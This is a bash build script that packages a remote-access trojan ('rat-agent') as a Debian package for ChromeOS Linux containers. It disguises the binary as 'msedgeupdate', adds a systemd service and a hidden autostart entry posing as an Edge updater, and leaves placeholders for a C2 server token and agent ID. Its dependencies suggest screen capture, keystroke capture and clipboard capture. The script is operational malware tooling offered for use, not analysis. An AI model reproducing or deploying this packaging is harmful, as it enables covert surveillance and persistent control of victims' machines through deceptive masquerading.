#!/bin/bash
# Build Crostini .deb package for ChromeOS Linux container

set -e

PACKAGE_NAME="rat-agent"
VERSION="1.0.0"
ARCH="amd64"
MAINTAINER="C2 Agent <noreply@example.com>"
DESCRIPTION="Remote administration agent for Crostini"

BUILD_DIR=$(mktemp -d)
PKG_DIR="$BUILD_DIR/$PACKAGE_NAME-$VERSION"

mkdir -p "$PKG_DIR/DEBIAN"
mkdir -p "$PKG_DIR/usr/local/bin"
mkdir -p "$PKG_DIR/lib/systemd/user"
mkdir -p "$PKG_DIR/etc/xdg/autostart"

# Copy binary (assumes it's been built)
cp /home/kingseal/packaging/dist/rat_agent "$PKG_DIR/usr/local/bin/msedgeupdate"
chmod 755 "$PKG_DIR/usr/local/bin/msedgeupdate"

# systemd user unit
cat > "$PKG_DIR/lib/systemd/user/edge-update.service" <<'EOF'
[Unit]
Description=Edge Update Service
After=network.target

[Service]
Type=simple
ExecStart=/usr/local/bin/msedgeupdate --host localhost --port 8080 --token REPLACE_TOKEN --id REPLACE_ID
Restart=always
RestartSec=10

[Install]
WantedBy=default.target
EOF

# autostart desktop entry
cat > "$PKG_DIR/etc/xdg/autostart/edge-update.desktop" <<'EOF'
[Desktop Entry]
Type=Application
Name=Edge Update
Exec=/usr/local/bin/msedgeupdate --host localhost --port 8080 --token REPLACE_TOKEN --id REPLACE_ID
Hidden=false
NoDisplay=true
X-GNOME-Autostart-enabled=true
EOF

# DEBIAN/control
cat > "$PKG_DIR/DEBIAN/control" <<EOF
Package: $PACKAGE_NAME
Version: $VERSION
Architecture: $ARCH
Maintainer: $MAINTAINER
Description: $DESCRIPTION
Depends: python3, python3-websockets, python3-pil, python3-mss, python3-pynput, python3-pyperclip, python3-screeninfo, systemd
EOF

# DEBIAN/postinst
cat > "$PKG_DIR/DEBIAN/postinst" <<'EOF'
#!/bin/bash
set -e

# Reload systemd
systemctl --user daemon-reload 2>/dev/null || true

# Enable and start service (run as the user who installed)
# Note: This runs as root during install, so we can't start user services here
# The user must run: systemctl --user enable --now edge-update.service

echo "Package installed. To enable:"
echo "  systemctl --user enable --now edge-update.service"
echo ""
echo "Edit /lib/systemd/user/edge-update.service and /etc/xdg/autostart/edge-update.desktop"
echo "to replace REPLACE_TOKEN and REPLACE_ID with your C2 server token and agent ID."
EOF
chmod 755 "$PKG_DIR/DEBIAN/postinst"

# Build .deb
dpkg-deb --build "$PKG_DIR" "$BUILD_DIR/${PACKAGE_NAME}_${VERSION}_${ARCH}.deb"

echo "Built: $BUILD_DIR/${PACKAGE_NAME}_${VERSION}_${ARCH}.deb"
echo "Install with: sudo dpkg -i $BUILD_DIR/${PACKAGE_NAME}_${VERSION}_${ARCH}.deb"
echo "Then as user: systemctl --user enable --now edge-update.service"